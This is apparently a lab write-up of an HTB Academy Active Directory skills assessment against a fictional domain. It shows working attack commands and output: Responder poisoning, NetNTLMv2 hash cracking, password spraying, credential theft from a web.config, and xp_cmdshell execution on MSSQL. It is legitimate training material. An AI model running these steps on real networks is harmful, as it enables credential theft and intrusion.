## Task

Our client Inlanefreight has contracted us again to perform a full-scope internal penetration test. The client is looking to find and remediate as many flaws as possible before going through a merger & acquisition process. The new CISO is particularly worried about more nuanced AD security flaws that may have gone unnoticed during previous penetration tests. The client is not concerned about stealth/evasive tactics and has also provided us with a Parrot Linux VM within the internal network to get the best possible coverage of all angles of the network and the Active Directory environment. Connect to the internal attack host via SSH (you can also connect to it using `xfreerdp` as shown in the beginning of this module) and begin looking for a foothold into the domain. Once you have a foothold, enumerate the domain and look for flaws that can be utilized to move laterally, escalate privileges, and achieve domain compromise.

Apply what you learned in this module to compromise the domain and answer the questions below to complete part II of the skills assessment.

> SSH to 10.129.69.100 (ACADEMY-EA-PAR01-SA2), with user "htb-student" and password "HTB_@cademy_stdnt!"


connecting to ssh:

```
ssh htb-student@10.129.69.100
The authenticity of host '10.129.69.100 (10.129.69.100)' can't be established.
ED25519 key fingerprint is: SHA256:V725mj/gY+cKN6lWeODp9siHpvL9GMNLqiuvihxvP+8
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:70: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.69.100' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
htb-student@10.129.69.100's password: 
Linux skills-par01 5.15.0-15parrot1-amd64 #1 SMP Debian 5.15.15-15parrot2 (2022-02-15) x86_64
 ____                      _     ____            
|  _ \ __ _ _ __ _ __ ___ | |_  / ___|  ___  ___ 
| |_) / _` | '__| '__/ _ \| __| \___ \ / _ \/ __|
|  __/ (_| | |  | | | (_) | |_   ___) |  __/ (__ 
|_|   \__,_|_|  |_|  \___/ \__| |____/ \___|\___|
                                                 



The programs included with the Parrot GNU/Linux are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Parrot GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sat Apr  9 18:29:27 2022 from 10.10.14.15

```

enumerating network interfaces:

```
ifconfig
docker0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 172.17.0.1  netmask 255.255.0.0  broadcast 172.17.255.255
        ether 02:42:33:e2:dd:c3  txqueuelen 0  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

ens192: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.129.69.100  netmask 255.255.0.0  broadcast 10.129.255.255
        inet6 fe80::4647:d933:289d:d2f  prefixlen 64  scopeid 0x20<link>
        inet6 dead:beef::646:263a:910f:aeb  prefixlen 64  scopeid 0x0<global>
        ether 00:50:56:8a:bf:77  txqueuelen 1000  (Ethernet)
        RX packets 1847  bytes 125872 (122.9 KiB)
        RX errors 0  dropped 44  overruns 0  frame 0
        TX packets 124  bytes 15820 (15.4 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

ens224: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.16.7.240  netmask 255.255.254.0  broadcast 172.16.7.255
        inet6 fe80::2957:2d31:5225:229a  prefixlen 64  scopeid 0x20<link>
        ether 00:50:56:8a:8e:e1  txqueuelen 1000  (Ethernet)
        RX packets 161  bytes 10395 (10.1 KiB)
        RX errors 0  dropped 6  overruns 0  frame 0
        TX packets 21  bytes 1574 (1.5 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 16  bytes 976 (976.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 16  bytes 976 (976.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

```

running responder

```
sudo responder -I ens224
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

           NBT-NS, LLMNR & MDNS Responder 3.0.6.0

  Author: Laurent Gaffie (laurent.gaffie@gmail.com)
  To kill this script hit CTRL-C


[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    DNS/MDNS                   [ON]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [OFF]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [ON]
    LDAP server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Fingerprint hosts          [OFF]

[+] Generic Options:
    Responder NIC              [ens224]
    Responder IP               [172.16.7.240]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP']

[+] Current Session Variables:
    Responder Machine Name     [WIN-Y58W0P38ETJ]
    Responder Domain Name      [J2XQ.LOCAL]
    Responder DCE-RPC Port     [47599]
[!] Error starting TCP server on port 3389, check permissions or other servers running.

[+] Listening for events...                                                                                                                                                                                                                

[*] [LLMNR]  Poisoned answer sent to 172.16.7.3 for name INLANEFRIGHT
[*] [MDNS] Poisoned answer sent to 172.16.7.3      for name INLANEFRIGHT.LOCAL
[*] [MDNS] Poisoned answer sent to 172.16.7.3      for name INLANEFRIGHT.LOCAL
[*] [LLMNR]  Poisoned answer sent to 172.16.7.3 for name INLANEFRIGHT
[*] Skipping previously captured hash for INLANEFREIGHT\AB920
[+] Exiting...

```

```
cat /usr/share/responder/logs/*.txt
AB920::INLANEFREIGHT:0c6498a2a4acd121:FC356D6ADC6D88DF90AC4AE7C5A81948:010100000000000080807217BC4DD80128BCE65BE5F2DD84000000000200080036004A004500310001001E00570049004E002D00500049004D003500300048005300500046004A00530004003400570049004E002D00500049004D003500300048005300500046004A0053002E0036004A00450031002E004C004F00430041004C000300140036004A00450031002E004C004F00430041004C000500140036004A00450031002E004C004F00430041004C000700080080807217BC4DD80106000400020000000800300030000000000000000000000000200000C2EF82380450C5C35E0A85FDD7EC2C1B4D7467DB93379E10636AA575B9984C570A0010000000000000000000000000000000000009002E0063006900660073002F0049004E004C0041004E0045004600520049004700480054002E004C004F00430041004C00000000000000000000000000

```

cracking the hash:

```
hashcat -m 5600 ab920.hash /usr/share/wordlists/rockyou.txt 
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-Intel(R) Core(TM) i5-10310U CPU @ 1.70GHz, 1469/2939 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 512 MB (1648 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

AB920::INLANEFREIGHT:7c276091d2b30628:f4840f0379aa7fa7046d3404c973de79:010100000000000080807217bc4dd801ffa5a218758f4c02000000000200080036004a004500310001001e00570049004e002d00500049004d003500300048005300500046004a00530004003400570049004e002d00500049004d003500300048005300500046004a0053002e0036004a00450031002e004c004f00430041004c000300140036004a00450031002e004c004f00430041004c000500140036004a00450031002e004c004f00430041004c000700080080807217bc4dd80106000400020000000800300030000000000000000000000000200000c2ef82380450c5c35e0a85fdd7ec2c1b4d7467db93379e10636aa575b9984c570a0010000000000000000000000000000000000009002e0063006900660073002f0049004e004c0041004e0045004600520049004700480054002e004c004f00430041004c00000000000000000000000000:weasal
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: AB920::INLANEFREIGHT:7c276091d2b30628:f4840f0379aa7...000000
Time.Started.....: Mon Nov 30 08:16:46 2026 (0 secs)
Time.Estimated...: Mon Nov 30 08:16:46 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   525.9 kH/s (3.23ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 290816/14344385 (2.03%)
Rejected.........: 0/290816 (0.00%)
Restore.Point....: 288768/14344385 (2.01%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: winers -> temyong
Hardware.Mon.#01.: Util: 47%

Started: Mon Nov 30 08:16:41 2026
Stopped: Mon Nov 30 08:16:47 2026

```

host discovery:

```
fping -asgq 172.16.7.0/24
172.16.7.3
172.16.7.50
172.16.7.60
172.16.7.240

     254 targets
       4 alive
     250 unreachable
       0 unknown addresses

    1000 timeouts (waiting for response)
    1004 ICMP Echos sent
       4 ICMP Echo Replies received
    1000 other ICMP received

 0.093 ms (min round trip time)
 0.999 ms (avg round trip time)
 1.67 ms (max round trip time)
        9.158 sec (elapsed real time)

```

```
┌─[✗]─[htb-student@skills-par01]─[~]
└──╼ $nmap -sC -sV 172.16.7.3                                                                                                                                                                                                               
Starting Nmap 7.92 ( https://nmap.org ) at 2026-11-30 08:19 EST
Nmap scan report for inlanefreight.local (172.16.7.3)
Host is up (0.071s latency).
Not shown: 989 closed tcp ports (conn-refused)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-30 13:19:09Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:dd:41 (VMware)
|_clock-skew: -3s
| smb2-time: 
|   date: 2026-11-30T13:19:10
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.27 seconds
```

```
┌─[htb-student@skills-par01]─[~]
└──╼ $nmap -sC -sV 172.16.7.50
Starting Nmap 7.92 ( https://nmap.org ) at 2026-11-30 08:19 EST
Nmap scan report for 172.16.7.50
Host is up (0.050s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-11-30T13:20:12+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=MS01.INLANEFREIGHT.LOCAL
| Not valid before: 2026-11-29T13:08:07
|_Not valid after:  2027-05-31T13:08:07
| rdp-ntlm-info: 
|   Target_Name: INLANEFREIGHT
|   NetBIOS_Domain_Name: INLANEFREIGHT
|   NetBIOS_Computer_Name: MS01
|   DNS_Domain_Name: INLANEFREIGHT.LOCAL
|   DNS_Computer_Name: MS01.INLANEFREIGHT.LOCAL
|   DNS_Tree_Name: INLANEFREIGHT.LOCAL
|   Product_Version: 10.0.17763
|_  System_Time: 2026-11-30T13:20:07+00:00
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2s, deviation: 0s, median: -2s
| smb2-time: 
|   date: 2026-11-30T13:20:07
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: MS01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:71:dd (VMware)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 27.25 seconds
```

```
┌─[htb-student@skills-par01]─[~]
└──╼ $nmap -sC -sV 172.16.7.60
Starting Nmap 7.92 ( https://nmap.org ) at 2026-11-30 08:20 EST
Nmap scan report for 172.16.7.60
Host is up (0.072s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-11-30T13:08:15
|_Not valid after:  2056-11-30T13:08:15
|_ssl-date: 2026-11-30T13:20:43+00:00; -2s from scanner time.
| ms-sql-ntlm-info: 
|   Target_Name: INLANEFREIGHT
|   NetBIOS_Domain_Name: INLANEFREIGHT
|   NetBIOS_Computer_Name: SQL01
|   DNS_Domain_Name: INLANEFREIGHT.LOCAL
|   DNS_Computer_Name: SQL01.INLANEFREIGHT.LOCAL
|   DNS_Tree_Name: INLANEFREIGHT.LOCAL
|_  Product_Version: 10.0.17763
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2s, deviation: 0s, median: -2s
| smb2-time: 
|   date: 2026-11-30T13:20:38
|_  start_date: N/A
| ms-sql-info: 
|   Windows server name: SQL01
|   172.16.7.60\SQLEXPRESS: 
|     Instance name: SQLEXPRESS
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|     TCP port: 1433
|_    Clustered: false
|_nbstat: NetBIOS name: SQL01, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:f1:9a (VMware)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.15 seconds
┌─[htb-student@skills-par01]─[~]
└──╼ $                                                         
```

Shares enum:

```
crackmapexec smb 172.16.7.3 -u ab920 -p weasal --shares                                                                                                                                                                               
SMB         172.16.7.3      445    DC01             [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:INLANEFREIGHT.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\ab920:weasal 
SMB         172.16.7.3      445    DC01             [+] Enumerated shares
SMB         172.16.7.3      445    DC01             Share           Permissions     Remark
SMB         172.16.7.3      445    DC01             -----           -----------     ------
SMB         172.16.7.3      445    DC01             ADMIN$                          Remote Admin
SMB         172.16.7.3      445    DC01             C$                              Default share
SMB         172.16.7.3      445    DC01             Department Shares READ            Share for department users
SMB         172.16.7.3      445    DC01             IPC$            READ            Remote IPC
SMB         172.16.7.3      445    DC01             NETLOGON        READ            Logon server share 
SMB         172.16.7.3      445    DC01             SYSVOL          READ            Logon server share 
┌─[htb-student@skills-par01]─[~]

```

```
smbmap -u ab920 -p weasal -H 172.16.7.3 -R "Department Shares"
[+] IP: 172.16.7.3:445  Name: inlanefreight.local                               
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        Department Shares                                       READ ONLY
        .\Department Shares\*
        dr--r--r--                0 Fri Apr  1 11:04:17 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:17 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    Accounting
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    Executives
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    Finance
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    HR
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    IT
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    Marketing
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    R&D
        .\Department Shares\Accounting\*
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:54 2022    Public
        .\Department Shares\Executives\*
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:49 2022    Public
        .\Department Shares\Finance\*
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:43 2022    Public
        .\Department Shares\HR\*
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:27 2022    Public
        .\Department Shares\IT\*
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:22 2022    Public
        .\Department Shares\Marketing\*
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:38 2022    Public
        .\Department Shares\R&D\*
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:33 2022    Public

```

Users enumeration

```
$crackmapexec smb 172.16.7.3 -u ab920 -p weasal --users | tee -a usernames.txt                                                                                                                                                         
SMB         172.16.7.3      445    DC01             [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:INLANEFREIGHT.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\ab920:weasal 
SMB         172.16.7.3      445    DC01             [+] Enumerated domain user(s)
SMB         172.16.7.3      445    DC01             INLANEFREIGHT.LOCAL\Administrator                  badpwdcount: 0 baddpwdtime: 2022-04-21 17:29:52.072801
SMB         172.16.7.3      445    DC01             INLANEFREIGHT.LOCAL\Guest                          badpwdcount: 0 baddpwdtime: 1600-12-31 19:03:58

```

```
grep -oP 'INLANEFREIGHT\.LOCAL\\\K\S+' usernames.txt > usernames2.txt
```

password spraying the users with a common password:

```
kerbrute passwordspray -d INLANEFREIGHT.LOCAL --dc 172.16.7.3 usernames2.txt Welcome1

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (9cfb81e) - 11/30/26 - Ronnie Flathers @ropnop

2026/11/30 08:31:13 >  Using KDC(s):
2026/11/30 08:31:13 >   172.16.7.3:88

2026/11/30 08:31:26 >  [+] VALID LOGIN:  BR086@INLANEFREIGHT.LOCAL:Welcome1
2026/11/30 08:31:26 >  Done! Tested 2902 logins (1 successes) in 13.672 seconds
```

Shares enumeration:

```
crackmapexec smb 172.16.7.3 -u br086 -p Welcome1 --shares                                                                                                                                                                             
SMB         172.16.7.3      445    DC01             [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:INLANEFREIGHT.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\br086:Welcome1 
SMB         172.16.7.3      445    DC01             [+] Enumerated shares
SMB         172.16.7.3      445    DC01             Share           Permissions     Remark
SMB         172.16.7.3      445    DC01             -----           -----------     ------
SMB         172.16.7.3      445    DC01             ADMIN$                          Remote Admin
SMB         172.16.7.3      445    DC01             C$                              Default share
SMB         172.16.7.3      445    DC01             Department Shares READ            Share for department users
SMB         172.16.7.3      445    DC01             IPC$            READ            Remote IPC
SMB         172.16.7.3      445    DC01             NETLOGON        READ            Logon server share 
SMB         172.16.7.3      445    DC01             SYSVOL          READ            Logon server share 

```

Reading the `web.config` disclosed:

```
smbmap -u br086 -p Welcome1 -H 172.16.7.3 -R "Department Shares"                                                                                                                                                                      
[+] IP: 172.16.7.3:445  Name: inlanefreight.local                               
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        Department Shares                                       READ ONLY
        .\Department Shares\*
        dr--r--r--                0 Fri Apr  1 11:04:17 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:17 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    Accounting
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    Executives
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    Finance
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    HR
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    IT
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    Marketing
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    R&D
        .\Department Shares\Accounting\*
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:51 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:17 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:54 2022    Public
        .\Department Shares\Executives\*
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:46 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:15 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:49 2022    Public
        .\Department Shares\Finance\*
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:41 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:12 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:43 2022    Public
        .\Department Shares\HR\*
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:25 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:04 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:27 2022    Public
        .\Department Shares\IT\*
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:19 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:56 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:22 2022    Public
        .\Department Shares\IT\Private\*
        dr--r--r--                0 Fri Apr  1 11:04:56 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:56 2022    ..
        dr--r--r--                0 Fri Apr  1 11:04:59 2022    Development
        .\Department Shares\IT\Private\Development\*
        dr--r--r--                0 Fri Apr  1 11:04:59 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:59 2022    ..
        fr--r--r--             1203 Fri Apr  1 11:05:02 2022    web.config
        .\Department Shares\Marketing\*
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:35 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:10 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:38 2022    Public
        .\Department Shares\R&D\*
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    .
        dr--r--r--                0 Fri Apr  1 11:04:30 2022    ..
        dr--r--r--                0 Fri Apr  1 11:05:07 2022    Private
        dr--r--r--                0 Fri Apr  1 11:04:33 2022    Public
┌─[htb-student@skills-par01]─[~]
└──╼ $                           
```

```
smbclient -U 'INLANEFREIGHT.LOCAL\br086' '//172.16.7.3/Department Shares' --password='Welcome1'                                                                                                                                       
Enter INLANEFREIGHT.LOCAL\br086's password: 
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Apr  1 11:04:01 2022
  ..                                  D        0  Fri Apr  1 11:04:01 2022
  Accounting                          D        0  Fri Apr  1 11:04:03 2022
  Executives                          D        0  Fri Apr  1 11:03:58 2022
  Finance                             D        0  Fri Apr  1 11:03:54 2022
  HR                                  D        0  Fri Apr  1 11:03:43 2022
  IT                                  D        0  Fri Apr  1 11:03:39 2022
  Marketing                           D        0  Fri Apr  1 11:03:50 2022
  R&D                                 D        0  Fri Apr  1 11:03:46 2022

                10328063 blocks of size 4096. 8142776 blocks available
smb: \> cd it
smb: \it\> cd private
smb: \it\private\> cd development
smb: \it\private\development\> get web.config
getting file \it\private\development\web.config of size 1203 as web.config (167.8 KiloBytes/sec) (average 167.8 KiloBytes/sec)
smb: \it\private\development\> 

```

```
cat web.config
<?xml version="1.0" encoding="utf-8"?>

<configuration> 
    <system.web>
       <membership>
           <providers>
               <add name="WebAdminMembershipProvider" type="System.Web.Administration.WebAdminMembershipProvider" />
           </providers>
       </membership>
       <httpModules>
              <add name="WebAdminModule" type="System.Web.Administration.WebAdminModule"/>
        </httpModules>
        <authentication mode="Windows"/>
        <authorization>
              <allow users="netdb"/>
        </authorization>
        <identity impersonate="true"/>
       <trust level="Full"/>
       <pages validateRequest="true"/>
       <globalization uiCulture="auto:en-US" />
           <masterDataServices>  
            <add key="ConnectionString" value="server=Environment.GetEnvironmentVariable("computername")+'\SQLEXPRESS;database=master;Integrated Security=SSPI;Pooling=true"/> 
       </masterDataServices>  
       <connectionStrings>
           <add name="ConString" connectionString="Environment.GetEnvironmentVariable("computername")+'\SQLEXPRESS';Initial Catalog=Northwind;User ID=netdb;Password=D@ta_bAse_adm1n!"/>
       </connectionStrings>
  </system.web>
</configuration>

```

Connecting to mssql:

```
impacket-mssqlclient netdb:'D@ta_bAse_adm1n!'@172.16.7.60
Impacket v0.9.24.dev1+20211013.152215.3fe2d73a - Copyright 2021 SecureAuth Corporation

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(SQL01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(SQL01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (150 7208) 
[!] Press help for extra shell commands
SQL> 

```

RCE:

```
SQL> EXECUTE sp_configure 'show advanced options', 1;
[*] INFO(SQL01\SQLEXPRESS): Line 185: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL> RECONFIGURE;
SQL> EXECUTE sp_configure 'xp_cmdshell', 1;
[*] INFO(SQL01\SQLEXPRESS): Line 185: Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL> RECONFIGURE;
SQL> exec xp_cmdshell 'whoami /all'
output                                                                                                                                                                                                                                                            

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   

NULL                                                                                                                                                                                                                                                              

USER INFORMATION                                                                                                                                                                                                                                                  

----------------                                                                                                                                                                                                                                                  

NULL                                                                                                                                                                                                                                                              

User Name                   SID                                                                                                                                                                                                                                   

=========================== ===============================================================                                                                                                                                                                       

nt service\mssql$sqlexpress S-1-5-80-3880006512-4290199581-1648723128-3569869737-3631323133                                                                                                                                                                       

NULL                                                                                                                                                                                                                                                              

NULL                                                                                                                                                                                                                                                              

GROUP INFORMATION                                                                                                                                                                                                                                                 

-----------------                                                                                                                                                                                                                                                 

NULL                                                                                                                                                                                                                                                              

Group Name                           Type             SID          Attributes                                                                                                                                                                                     

==================================== ================ ============ ==================================================                                                                                                                                             

Mandatory Label\High Mandatory Level Label            S-1-16-12288                                                                                                                                                                                                

Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group                                                                                                                                             

BUILTIN\Performance Monitor Users    Alias            S-1-5-32-558 Mandatory group, Enabled by default, Enabled group                                                                                                                                             

BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group                                                                                                                                             

NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group                                                                                                                                             

CONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group                                                                                                                                             

NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group                                                                                                                                             

